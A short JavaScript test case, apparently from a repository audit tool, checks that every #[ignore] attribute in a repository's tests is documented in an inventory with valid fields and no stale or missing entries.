test("TASK-736 real repo: every #[ignore] is documented with valid fields and no stale entry", () => {
  const checked = checkIgnoredInventory(REPO);
  assert.deepEqual(checked.problems, [], checked.problems.join("\n"));
  assert.equal(checked.summary.scanned, checked.summary.documented);
  assert.ok(checked.summary.scanned >= 80, "current repository has 83+ ignore attributes at audit base");
  assert.equal(checked.summary.pass + checked.summary.notRun, checked.summary.documented);
  const undocumented = checked.diff.undocumented.map((u) => u.file + "::" + u.test);
  assert.deepEqual(undocumented, []);
});
